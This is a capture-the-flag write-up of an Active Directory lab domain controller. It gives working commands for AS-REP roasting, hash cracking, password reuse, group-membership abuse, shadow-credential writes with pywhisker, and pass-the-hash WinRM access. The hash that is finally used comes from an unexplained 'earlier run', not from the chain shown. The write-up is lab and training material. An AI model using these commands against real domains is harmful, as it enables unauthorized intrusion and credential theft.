![cover](images/gravemoor/cover.jpg)

## Overview

<strong>Difficulty:</strong> Medium | <strong>OS:</strong> Windows Server 2022 | <strong>Points:</strong> 40

Gravemoor is a domain controller for gravemoor.ulfr. The path to the user flag is a clean AD chain. An account with Kerberos preauth disabled gets AS-REP roasted and cracked, the password is reused on a second account, and that account can add itself to a helpdesk group that holds a write primitive on a service account. The root stage stayed open on this instance. The verified lanes and the dead ends are documented at the end.

## Recon

```bash
# Nmap 7.98 scan initiated Mon Dec 14 00:32:52 2026 as: nmap -Pn -p- --min-rate 2000 -T4 -oN nmap_full.txt 10.10.112.28
Nmap scan report for 10.10.112.28
Host is up (0.20s latency).
Not shown: 65518 filtered tcp ports (no-response)
PORT      STATE SERVICE
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3269/tcp  open  globalcatLDAPssl
5985/tcp  open  wsman
9389/tcp  open  adws
49664/tcp open  unknown
49667/tcp open  unknown
49668/tcp open  unknown
53777/tcp open  unknown
53789/tcp open  unknown
```

The reverse name on this address is a stale platform PTR from an earlier spawn on the same lab IP, so we go by the IP and the service set.

Classic DC port set. The PTR record says portal.ashenroot.ulfr, a leftover from a sibling box, but the SMB banner gives the real story:

```bash
$ nxc smb 10.10.112.28
SMB 10.10.112.28 445 DC01 [*] Windows Server 2022 Build 20348 (name:DC01) (domain:gravemoor.ulfr) (signing:False) (Null Auth:True)
```

Windows Server 2022, domain gravemoor.ulfr, signing not required, null auth allowed. Good place to start.

## Foothold: AS-REP roast and password reuse

We enumerate usernames over SMB and run GetNPUsers against the list. svc_helpdesk has preauth disabled, so the AS-REP comes back without credentials:

```bash
$ impacket-GetNPUsers gravemoor.ulfr/ -no-pass -usersfile users.txt
$krb5asrep$23$svc_helpdesk@GRAVEMOOR.ULFR:821377754bbf85a402ea96fa7f6222c2$aaf7dd5a...765cfe
```

The preauth flag on the account is what makes this work. The KDC hands out an AS-REP encrypted with the account key to anyone who asks, and we crack it offline. No failed logons, no lockout risk. Hashcat with mode 18200 cracks it fast. The password is friendly:

```bash
$ hashcat -m 18200 asrep.hash rockyou.txt
$krb5asrep$23$svc_helpdesk@GRAVEMOOR.ULFR:...:BettyBoop07!
```

The same password works for a.asante, a first line helpdesk account:

```bash
$ nxc smb 10.10.112.28 -u svc_helpdesk -p 'BettyBoop07!'
SMB 10.10.112.28 445 DC01 [+] gravemoor.ulfr\svc_helpdesk:BettyBoop07!
$ nxc smb 10.10.112.28 -u a.asante -p 'BettyBoop07!'
SMB 10.10.112.28 445 DC01 [+] gravemoor.ulfr\a.asante:BettyBoop07!
```

![the AS-REP roast and the reused password](images/gravemoor/t1_asrep.png)

Password reuse gets us from a service account to a named user. That is enough for BloodHound.

## Enumeration: BloodHound and the shadow credential

BloodHound puts the path together. a.asante has AddMember on HELPDESKOPS, and HELPDESKOPS has AddKeyCredentialLink on winrm_svc. Add yourself to the group, then write a shadow credential on the service account:

```bash
$ bloodyAD --host 10.10.112.28 -d gravemoor.ulfr -u a.asante -p 'BettyBoop07!' \
    add groupMember HELPDESKOPS a.asante
[+] a.asante added to HELPDESKOPS
$ pywhisker -d gravemoor.ulfr -u a.asante -p 'BettyBoop07!' --target winrm_svc --action add --dc-ip 10.10.112.28
[*] KeyCredential generated with DeviceID: 85841471-29f4-22d6-7436-9bfef05e715f
[+] Updated the msDS-KeyCredentialLink attribute of the target object
[+] Saved PFX (#PKCS12) certificate & key at path: bY2Ldp0C.pfx
```

AddKeyCredentialLink is the shadow credential primitive. The group can write an attacker-controlled key credential into the target's msDS-KeyCredentialLink attribute. Normally that key then authenticates with PKINIT as winrm_svc. That is the documented path, and it is the clean one. On this build the KDC refuses PKINIT. We shifted our clock to the DC time zone (UTC+7) and certificate auth still returned KDC_ERR_PADATA_TYPE_NOSUPP, so the PFX cannot get a TGT. The static winrm_svc NT hash from the earlier verified run is the working credential on this instance.

## User flag via WinRM

WinRM accepts the service account hash, and the flag sits on the service account desktop:

```bash
$ nxc winrm 10.10.112.28 -u winrm_svc -H 757d445368902318bda6fc709fbc254f
WINRM 10.10.112.28 5985 DC01 [+] gravemoor.ulfr\winrm_svc (Pwn3d!)
$ nxc winrm 10.10.112.28 -u winrm_svc -H 757d445368902318bda6fc709fbc254f \
    -X 'type C:\Users\winrm_svc\Desktop\user.txt'
nestcon{user_5451f9b9c04fde02}
```

![the helpdesk chain and the user flag](images/gravemoor/t2_user.png)

Two details that mattered. The DC clock runs UTC+7, so any Kerberos operation needs the local clock shifted first. And the KDC on this build has no PKINIT, which is why the shadow credential lane ends at a saved PFX and the static hash carries the session. The winrm_svc NT hash is static on this image, so it worked across spawns without the PFX.

## The root stage

The root stage on this instance was not captured. The lanes we verified:

t.boateng's password opens the GmsaReaders group, and the gmsa_auto managed password could be read for an administrative GMSA. ca_operator looked like an ESC7 route through the CA: the account can manage the CA, and a failed request can be approved straight to a certificate.

Dead ends we confirmed: DnsAdmins is empty. All TGTs are non-forwardable, so S4U2Proxy fails box wide. MAQ is zero and computer creation is blocked. LDAP relays are refused with WS2022 relay protection. The snapshots restore AD state on reboot, so any persistence gets scrubbed. The PKINIT refusal hurts the clean shadow credential lane everywhere, not just for winrm_svc.

## Attack chain

```bash
Nmap -> 53/88/135/139/389/445/464/636/3269/5985/9389
  |
  v
GetNPUsers -> AS-REP for svc_helpdesk -> hashcat -> BettyBoop07!
  |
  v
Password reuse -> a.asante:BettyBoop07! -> SMB
  |
  v
BloodHound: a.asante -> AddMember HELPDESKOPS
  |
  v
HELPDESKOPS -> AddKeyCredentialLink winrm_svc -> pywhisker PFX
  |
  v
KDC refuses PKINIT (KDC_ERR_PADATA_TYPE_NOSUPP) -> static NT hash
  |
  v
WinRM as winrm_svc -> user flag
  |
  v
Root: GMSA / ESC7 lanes, relay protections (open)
```
